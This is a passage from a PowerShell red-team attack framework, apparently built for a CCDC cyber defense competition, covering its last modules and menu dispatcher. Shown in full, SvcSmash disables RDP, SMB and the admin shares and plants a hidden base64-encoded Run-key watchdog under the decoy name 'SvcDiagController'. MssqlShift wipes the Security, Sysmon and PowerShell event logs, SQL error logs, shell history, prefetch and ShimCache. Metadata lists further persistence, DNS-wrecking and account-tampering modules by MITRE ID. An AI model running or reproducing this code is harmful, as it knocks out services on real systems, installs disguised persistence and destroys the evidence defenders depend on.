    Write-Success "PortFence complete"
    Write-Warn "Ports 1433/3389/445 BLOCKED inbound -- scoring checks will fail"
}

# =============================================================================
# MODULE 13 -- SvcSmash  (T1489 / T1562.004)  [MSSQL only]
# RDP disable + SMB hardening + watchdog Run keys
# =============================================================================

function Invoke-SvcSmash {
    Write-Section "SvcSmash -- T1489 RDP Disable + SMB Hardening [MSSQL]"

    # -- RDP disable --------------------------------------------------------
    Write-Section "Phase A -- RDP Disable"
    try {
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' `
            -Name 'fDenyTSConnections' -Value 1 -Type DWord -Force
        Write-Success "fDenyTSConnections=1 -- RDP connections refused"
    } catch { Write-Err "fDenyTSConnections change failed: $_" }

    try {
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' `
            -Name 'PortNumber' -Value 53389 -Type DWord -Force
        Write-Success "RDP listener port changed to 53389"
    } catch { Write-Err "RDP port change failed: $_" }

    try {
        Stop-Service -Name 'TermService' -Force -ErrorAction SilentlyContinue
        Set-Service  -Name 'TermService' -StartupType Disabled -ErrorAction SilentlyContinue
        Write-Success "TermService stopped and disabled"
    } catch { Write-Err "TermService disable failed: $_" }

    # -- SMB hardening ------------------------------------------------------
    Write-Section "Phase B -- SMB Protocol Disable"

    try {
        Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force -ErrorAction Stop
        Write-Success "SMBv1 disabled"
    } catch {
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters' `
            -Name 'SMB1' -Value 0 -Type DWord -Force -ErrorAction SilentlyContinue
        Write-Warn "SMBv1 disabled via registry (requires restart)"
    }

    try {
        Set-SmbServerConfiguration -EnableSMB2Protocol $false -Force -ErrorAction Stop
        Write-Success "SMBv2/v3 disabled -- SMB scoring will fail"
    } catch { Write-Err "SMBv2 disable failed: $_" }

    try {
        Stop-Service -Name 'LanmanServer' -Force -ErrorAction SilentlyContinue
        Set-Service  -Name 'LanmanServer' -StartupType Disabled -ErrorAction SilentlyContinue
        Write-Success "LanmanServer stopped and disabled"
    } catch { Write-Err "LanmanServer disable failed: $_" }

    try {
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters' `
            -Name 'AutoShareServer' -Value 0 -Type DWord -Force
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters' `
            -Name 'AutoShareWks' -Value 0 -Type DWord -Force
        @('C$', 'ADMIN$', 'IPC$') | ForEach-Object {
            try { Remove-SmbShare -Name $_ -Force -ErrorAction SilentlyContinue } catch {}
        }
        Write-Success "Admin shares disabled and removed"
    } catch {}

    # -- Watchdog -----------------------------------------------------------
    $watchPayload = @"
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' ``
    -Name 'fDenyTSConnections' -Value 1 -Type DWord -Force -ErrorAction SilentlyContinue
`$svc = Get-Service 'TermService' -ErrorAction SilentlyContinue
if (`$svc -and `$svc.Status -eq 'Running') { Stop-Service 'TermService' -Force -ErrorAction SilentlyContinue }
`$svc2 = Get-Service 'LanmanServer' -ErrorAction SilentlyContinue
if (`$svc2 -and `$svc2.Status -eq 'Running') { Stop-Service 'LanmanServer' -Force -ErrorAction SilentlyContinue }
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'SvcDiagController' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "SvcSmash watchdog Run key planted"
    } catch { Write-Err "Watchdog Run key failed: $_" }

    Write-Success "SvcSmash complete"
    Write-Info "RDP: disabled (port->53389, TermService stopped)  SMB: SMBv1+v2 off, LanmanServer stopped"
}

# =============================================================================
# MODULE 14 -- MssqlShift  (T1070)  [MSSQL only]
# Anti-forensics cleanup for MSSQL disruption artifacts
# Cleans indicators -- service disruption stays in place.
# Run before GraveyardShift.
# =============================================================================

function Invoke-MssqlShift {
    Write-Section "MssqlShift -- T1070 Anti-Forensics for MSSQL Artifacts [MSSQL]"
    Write-Warn "Cleans indicators only -- service disruption remains in place"

    # -- Clear event logs ---------------------------------------------------
    @(
        'Security', 'System', 'Application',
        'Microsoft-Windows-PowerShell/Operational',
        'Windows PowerShell',
        'Microsoft-Windows-Sysmon/Operational',
        'Microsoft-Windows-TaskScheduler/Operational',
        'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational',
        'Microsoft-Windows-SMBServer/Operational'
    ) | ForEach-Object {
        try { & "$env:SystemRoot\System32\wevtutil.exe" cl "$_" 2>$null; Write-Success "Cleared: $_" } catch {}
    }

    # -- Cycle SQL error log and clean old logs -----------------------------
    if ($script:SqlConnStr) {
        _Invoke-SQL -ConnString $script:SqlConnStr -Query "EXEC sp_cycle_errorlog" -NonQuery | Out-Null
    }
    $instanceKey = _Get-SqlInstanceKey
    if ($instanceKey) {
        $sqlSetupPath = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$instanceKey\Setup"
        $sqlDir = (Get-ItemProperty -Path $sqlSetupPath -ErrorAction SilentlyContinue).SQLDataRoot
        if ($sqlDir -and (Test-Path "$sqlDir\Log")) {
            Get-ChildItem -Path "$sqlDir\Log" -Filter 'ERRORLOG*' -ErrorAction SilentlyContinue |
                Where-Object { $_.Name -ne 'ERRORLOG' } |
                ForEach-Object { try { Remove-Item $_.FullName -Force; Write-Success "Removed: $($_.Name)" } catch {} }
        }
    }

    # -- Clear PS ReadLine history ------------------------------------------
    Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        $hist = "$($_.FullName)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
        if (Test-Path $hist) { try { Remove-Item $hist -Force; Write-Success "Cleared: $hist" } catch {} }
    }

    # -- Prefetch cleanup ---------------------------------------------------
    $pf = "$env:SystemRoot\Prefetch"
    @('POWERSHELL.EXE-*.pf', 'SQLCMD.EXE-*.pf', 'SC.EXE-*.pf') | ForEach-Object {
        Get-Item -Path "$pf\$_" -ErrorAction SilentlyContinue | ForEach-Object {
            try { Remove-Item $_.FullName -Force; Write-Success "Removed prefetch: $($_.Name)" } catch {}
        }
    }

    # -- Remove MSSQL watchdog Run keys ------------------------------------
    @('SqlDiagnosticHelper', 'NetDiagCacheHelper', 'SvcDiagController') | ForEach-Object {
        try {
            Remove-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
                -Name $_ -Force -ErrorAction Stop
            Write-Success "Removed Run key: $_"
        } catch {}
    }
    Write-Warn "MSSQL watchdog Run keys removed -- re-run PortFence/SvcSmash if blue team reverts"

    # -- ShimCache wipe ----------------------------------------------------
    try {
        Remove-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache' `
            -Name 'AppCompatCache' -Force -ErrorAction Stop
        Write-Success "ShimCache cleared"
    } catch {}

    Write-Success "MssqlShift complete"
}

# =============================================================================
# MODULE METADATA
# =============================================================================

$_ModuleOrder = @(
    'GhostThread',
    'ActiveSetup',
    'PrintProcessor',
    'NetshHook',
    'ShimSham',
    'BoneYard',
    'SIPProvider',
    'SqlPoison',
    'SqlConfig',
    'SqlAgent',
    'PortFence',
    'SvcSmash',
    'MssqlShift',
    'DNSWreck',
    'WinRMWreck',
    'PingFence',
    'GraveyardShift'
)

$_RoleFilter = @{
    'GhostThread'    = $null
    'ActiveSetup'    = $null
    'PrintProcessor' = $null
    'NetshHook'      = $null
    'ShimSham'       = $null
    'BoneYard'       = 'IsAD'
    'SIPProvider'    = $null
    'SqlPoison'      = 'IsMSSQL'
    'SqlConfig'      = 'IsMSSQL'
    'SqlAgent'       = 'IsMSSQL'
    'PortFence'      = 'IsMSSQL'
    'SvcSmash'       = 'IsMSSQL'
    'MssqlShift'     = 'IsMSSQL'
    'DNSWreck'       = 'IsAD'
    'WinRMWreck'     = 'IsAD'
    'PingFence'      = $null
    'GraveyardShift' = $null
}

$_ModuleMitre = @{
    'GhostThread'    = 'T1574.012'
    'ActiveSetup'    = 'T1547.014'
    'PrintProcessor' = 'T1547.012'
    'NetshHook'      = 'T1546.007'
    'ShimSham'       = 'T1546.011'
    'BoneYard'       = 'T1078.002/T1098'
    'SIPProvider'    = 'T1553.003/T1553.004'
    'SqlPoison'      = 'T1098.001/T1505.001'
    'SqlConfig'      = 'T1562'
    'SqlAgent'       = 'T1053.002'
    'PortFence'      = 'T1562.004'
    'SvcSmash'       = 'T1489/T1562.004'
    'MssqlShift'     = 'T1070'
    'DNSWreck'       = 'T1562.004/T1565.001'
    'WinRMWreck'     = 'T1489/T1562.004'
    'PingFence'      = 'T1562.004'
    'GraveyardShift' = 'T1070'
}

$_ModuleRole = @{
    'GhostThread'    = 'All'
    'ActiveSetup'    = 'All'
    'PrintProcessor' = 'All'
    'NetshHook'      = 'All'
    'ShimSham'       = 'All'
    'BoneYard'       = 'DC only'
    'SIPProvider'    = 'All'
    'SqlPoison'      = 'MSSQL only'
    'SqlConfig'      = 'MSSQL only'
    'SqlAgent'       = 'MSSQL only'
    'PortFence'      = 'MSSQL only'
    'SvcSmash'       = 'MSSQL only'
    'MssqlShift'     = 'MSSQL only'
    'DNSWreck'       = 'AD only'
    'WinRMWreck'     = 'AD only'
    'PingFence'      = 'All'
    'GraveyardShift' = 'All (LAST)'
}

$_nameAliases = @{
    '1'  = 'GhostThread';    'ghostthread'    = 'GhostThread';    'ghost'    = 'GhostThread';    'corprofiler' = 'GhostThread'
    '2'  = 'ActiveSetup';    'activesetup'    = 'ActiveSetup';    'active'   = 'ActiveSetup';    'setup'       = 'ActiveSetup'
    '3'  = 'PrintProcessor'; 'printprocessor' = 'PrintProcessor'; 'print'    = 'PrintProcessor'; 'pp'          = 'PrintProcessor'
    '4'  = 'NetshHook';      'netshhook'      = 'NetshHook';      'netsh'    = 'NetshHook';      'hook'        = 'NetshHook'
    '5'  = 'ShimSham';       'shimsham'       = 'ShimSham';       'shim'     = 'ShimSham';       'sdb'         = 'ShimSham'
    '6'  = 'BoneYard';       'boneyard'       = 'BoneYard';       'bone'     = 'BoneYard';       'dsrm'        = 'BoneYard';       'ad'      = 'BoneYard'
    '7'  = 'SIPProvider';    'sipprovider'    = 'SIPProvider';    'sip'      = 'SIPProvider';    'trust'       = 'SIPProvider';    'cert'    = 'SIPProvider'
    '8'  = 'SqlPoison';      'sqlpoison'      = 'SqlPoison';      'poison'   = 'SqlPoison';      'sql'         = 'SqlPoison'
    '9'  = 'SqlConfig';      'sqlconfig'      = 'SqlConfig';      'config'   = 'SqlConfig';      'port'        = 'SqlConfig'
    '10' = 'SqlAgent';       'sqlagent'       = 'SqlAgent';       'agent'    = 'SqlAgent';       'job'         = 'SqlAgent'
    '11' = 'PortFence';      'portfence'      = 'PortFence';      'fence'    = 'PortFence';      'fw'          = 'PortFence'
    '12' = 'SvcSmash';       'svcsmash'       = 'SvcSmash';       'smash'    = 'SvcSmash';       'rdp'         = 'SvcSmash'
    '13' = 'MssqlShift';     'mssqlshift'     = 'MssqlShift';     'mshift'   = 'MssqlShift'
    '14' = 'DNSWreck';       'dnswreck'       = 'DNSWreck';       'dns'      = 'DNSWreck';       'dnsdestroy' = 'DNSWreck'
    '15' = 'WinRMWreck';     'winrmwreck'     = 'WinRMWreck';     'winrm'    = 'WinRMWreck';     'rmwreck'    = 'WinRMWreck'
    '16' = 'PingFence';      'pingfence'      = 'PingFence';      'ping'     = 'PingFence';      'icmp'       = 'PingFence'
    '17' = 'GraveyardShift'; 'graveyardshift' = 'GraveyardShift'; 'graveyard'= 'GraveyardShift'; 'cleanup'     = 'GraveyardShift'
}

# =============================================================================
# DISPLAY / MENU FUNCTIONS
# =============================================================================

function Resolve-ModuleName {
    param([string]$Token)
    $key = $Token.ToLower().Trim()
    if ($_nameAliases.ContainsKey($key)) { return $_nameAliases[$key] }
    $match = $_ModuleOrder | Where-Object { $_.ToLower() -eq $key }
    if ($match) { return $match }
    Write-Warn "Unrecognized module token: '$Token'"
    return $null
}

function Get-RoleAvailable {
    param([string]$ModName)
    $roleVar = $_RoleFilter[$ModName]
    if (-not $roleVar) { return $true }
    if ($roleVar -eq 'IsAD')    { return $script:IsAD    }
    if ($roleVar -eq 'IsMSSQL') { return $script:IsMSSQL }
    return $true
}

function Show-Status {
    $state = Read-StateFile
    Write-Host ""
    Write-Host "=================== P5 Module State ===================" -ForegroundColor Cyan
    Write-Host ("  {0,-20} {1,-10} {2,-21} {3}" -f "Module", "Status", "Timestamp", "Notes") -ForegroundColor DarkCyan
    Write-Host "-------------------------------------------------------" -ForegroundColor DarkCyan
    foreach ($modName in $_ModuleOrder) {
        $row       = $state[$modName]
        $status    = if ($row) { $row.Status    } else { '-'  }
        $timestamp = if ($row) { $row.Timestamp } else { '-'  }
        $notes     = if ($row) { $row.Notes     } else { ''   }
        $color = switch ($status) {
            'SUCCESS' { 'Green'  }
            'FAILED'  { 'Red'    }
            'RUNNING' { 'Yellow' }
            default   { 'Gray'   }
        }
        Write-Host ("  {0,-20} {1,-10} {2,-21} {3}" -f $modName,$status,$timestamp,$notes) `
            -ForegroundColor $color
    }
    Write-Host "=======================================================" -ForegroundColor Cyan
    Write-Host ""
    Write-Info "State file: $script:StateFile"
    Write-Host ""
}

function Show-Menu {
    $state = Read-StateFile
    Write-Host ""
    Write-Host "╔══════════════════════════════════════════════════════════════════════╗" -ForegroundColor Magenta
    Write-Host ("║  CCDC P5 COMBINED  |  AD:{0,-5}  MSSQL:{1,-5}  Agent:{2,-5}  14 mods  ║" -f `
        $(if ($script:IsAD)       { 'YES ' } else { 'NO  ' }),
        $(if ($script:IsMSSQL)    { 'YES ' } else { 'NO  ' }),
        $(if ($script:IsSQLAgent) { 'YES ' } else { 'NO  ' })) -ForegroundColor Magenta
    Write-Host "╠═══╦══════════════════╦═════════════════════╦══════════╦═════════════╣" -ForegroundColor Magenta
    Write-Host "║ # ║ Module           ║ MITRE               ║ Role     ║ Status      ║" -ForegroundColor Magenta
    Write-Host "╠═══╬══════════════════╬═════════════════════╬══════════╬═════════════╣" -ForegroundColor Magenta

    $i = 1
    foreach ($modName in $_ModuleOrder) {
        $row     = $state[$modName]
        $status  = if ($row) { $row.Status } else { '-' }
        $roleOk  = Get-RoleAvailable $modName
        $roleLabel = $_ModuleRole[$modName]
        $mitre   = $_ModuleMitre[$modName]

        if (-not $roleOk) {
            $statusLabel = 'N/A     '
            $lineColor   = 'DarkGray'
        } else {
            $statusLabel = switch ($status) {
                'SUCCESS' { 'SUCCESS  ' }
                'FAILED'  { 'FAILED   ' }
                'RUNNING' { 'RUNNING  ' }
                default   { '-        ' }
            }
            $lineColor = switch ($status) {
                'SUCCESS' { 'Green'  }
                'FAILED'  { 'Red'    }
                'RUNNING' { 'Yellow' }
                default   { 'White'  }
            }
        }

        Write-Host ("║ {0} ║ {1,-16} ║ {2,-19} ║ {3,-8} ║ {4,-11} ║" -f `
            $i, $modName, $mitre, $roleLabel, $statusLabel.Trim()) -ForegroundColor $lineColor
        $i++
    }

    Write-Host "╠═══╩══════════════════╩═════════════════════╩══════════╩═════════════╣" -ForegroundColor Magenta
    Write-Host "║  Enter: number(s)  name(s)  A=All  Q=Quit                           ║" -ForegroundColor DarkMagenta
    Write-Host "║  GraveyardShift requires passphrase -- run AFTER all others          ║" -ForegroundColor DarkMagenta
    Write-Host "╚══════════════════════════════════════════════════════════════════════╝" -ForegroundColor Magenta
    Write-Host ""
}

# =============================================================================
# RUN-MODULES -- ordered dispatch with role gating and state tracking
# =============================================================================

function Run-Modules {
    param([string[]]$Selection)

    $toRun = $_ModuleOrder | Where-Object { $_ -in $Selection }

    if ($toRun.Count -eq 0) {
        Write-Warn "No modules to run (empty selection or all filtered by role)"
        return
    }

    $sessionResults = @{}

    foreach ($modName in $toRun) {

        if (-not (Get-RoleAvailable $modName)) {
            $roleVar = $_RoleFilter[$modName]
            Write-Warn "SKIP: $modName requires role '$roleVar' -- not detected on this machine"
            $sessionResults[$modName] = 'SKIPPED(role)'
            continue
        }

        $currentState = (Read-StateFile)[$modName]
        if ($Resume -and $currentState -and $currentState.Status -eq 'SUCCESS') {
            Write-Info "RESUME: Skipping $modName (already SUCCESS at $($currentState.Timestamp))"
            $sessionResults[$modName] = 'SKIPPED(resume)'
            continue
        }

        Set-ModuleState -Module $modName -Status 'RUNNING'

        Write-Host ""
        Write-Host "╔══════════════════════════════════════════════════════════════════════╗" -ForegroundColor Cyan
        Write-Host ("║  Running: {0,-59} ║" -f $modName) -ForegroundColor Cyan
        Write-Host "╚══════════════════════════════════════════════════════════════════════╝" -ForegroundColor Cyan

        $sw     = [System.Diagnostics.Stopwatch]::StartNew()
        $status = 'SUCCESS'

        try {
            switch ($modName) {
                'GhostThread'    { Invoke-GhostThread    }
                'ActiveSetup'    { Invoke-ActiveSetup    }
                'PrintProcessor' { Invoke-PrintProcessor }
                'NetshHook'      { Invoke-NetshHook      }
                'ShimSham'       { Invoke-ShimSham       }
                'BoneYard'       { Invoke-BoneYard       }
                'SIPProvider'    { Invoke-SIPProvider    }
                'SqlPoison'      { Invoke-SqlPoison      }
                'SqlConfig'      { Invoke-SqlConfig      }
                'SqlAgent'       { Invoke-SqlAgent       }
                'PortFence'      { Invoke-PortFence      }
                'SvcSmash'       { Invoke-SvcSmash       }
                'MssqlShift'     { Invoke-MssqlShift     }
                'DNSWreck'       { Invoke-DNSWreck       }
                'WinRMWreck'     { Invoke-WinRMWreck     }
                'PingFence'      { Invoke-PingFence      }
                'GraveyardShift' { Invoke-GraveyardShift }
            }
        } catch {
            Write-Err "Module $modName threw an unhandled exception: $_"
            $status = 'FAILED'
        }

        $sw.Stop()
        $elapsed = "$([int]$sw.Elapsed.TotalSeconds)s"

        if ($status -eq 'SUCCESS') {
            Write-Success "$modName complete ($elapsed)"
        } else {
            Write-Err "$modName FAILED ($elapsed)"
        }

        Set-ModuleState -Module $modName -Status $status -Notes $elapsed
        $sessionResults[$modName] = $status
    }

    Write-Host ""
    Write-Host "========================= Session Summary =========================" -ForegroundColor Cyan
    foreach ($m in $toRun) {
        $r = $sessionResults[$m]
        $color = switch -Wildcard ($r) {
            'SUCCESS'   { 'Green'    }
            'FAILED'    { 'Red'      }
            'SKIPPED*'  { 'DarkGray' }
            default     { 'Yellow'   }
        }
        Write-Host ("  {0,-24}  {1}" -f $m, $r) -ForegroundColor $color
    }
    Write-Host "===================================================================" -ForegroundColor Cyan
    Write-Host ""
}

# =============================================================================
# ROLE DETECTION
# =============================================================================

$script:IsAD       = $null -ne (Get-Service -Name 'NTDS'           -ErrorAction SilentlyContinue)
$script:IsMSSQL    = $null -ne (Get-Service -Name 'MSSQLSERVER'    -ErrorAction SilentlyContinue)
$script:IsSQLAgent = $null -ne (Get-Service -Name 'SQLSERVERAGENT' -ErrorAction SilentlyContinue) -and
                     (Get-Service -Name 'SQLSERVERAGENT' -ErrorAction SilentlyContinue).Status -eq 'Running'

# =============================================================================
# BANNER
# =============================================================================

function Show-Banner {
    Write-Host ""
    Write-Host " ///////////////////////////////\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\" -ForegroundColor Red
    Write-Host "   CCDC WINDOWS -- PHASE 5 COMBINED (14 MODULES)" -ForegroundColor Red
    Write-Host "   GhostThread . ActiveSetup . PrintProcessor . NetshHook" -ForegroundColor DarkRed
    Write-Host "   ShimSham . BoneYard . SIPProvider . GraveyardShift" -ForegroundColor DarkRed
    Write-Host "   SqlPoison . SqlConfig . SqlAgent . PortFence . SvcSmash . MssqlShift" -ForegroundColor DarkRed
    Write-Host "   P1-P4 gaps (all boxes) + MSSQL disruption (MSSQL box only)" -ForegroundColor DarkYellow
    Write-Host " \\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\///////////////////////////////  " -ForegroundColor Red
    Write-Host ""
}

# =============================================================================
# MAIN
# =============================================================================

Show-Banner
Write-Info "Detected roles: AD=$($script:IsAD)  MSSQL=$($script:IsMSSQL)  SQLAgent=$($script:IsSQLAgent)"
Write-Host ""

if ($Status) {
    Show-Status
    exit 0
}

if ($All) {
    Run-Modules $_ModuleOrder
    exit 0
}

if ($Modules.Count -gt 0) {
    $resolved = @($Modules | ForEach-Object { Resolve-ModuleName $_ } | Where-Object { $_ })
    if ($resolved.Count -eq 0) {
        Write-Err "No valid module names or numbers in -Modules parameter."
        exit 1
    }
    Run-Modules $resolved
    exit 0
}

# Interactive menu loop
while ($true) {
    Show-Menu
    $choice = Read-Host "Choice"

    if ($choice -match '^[Qq]') {
        Write-Info "Session ended."
        Show-Status
        break
    }

    if ($choice -match '^[Aa]') {
        Run-Modules $_ModuleOrder
        continue
    }

    $tokens    = $choice -split '[,\s]+' | Where-Object { $_.Trim() }
    $selection = @($tokens | ForEach-Object { Resolve-ModuleName $_ } | Where-Object { $_ })

    if ($selection.Count -gt 0) {
        Run-Modules $selection
    } else {
        Write-Warn "No valid module names or numbers recognized. Type A or module number(s)."
    }
}
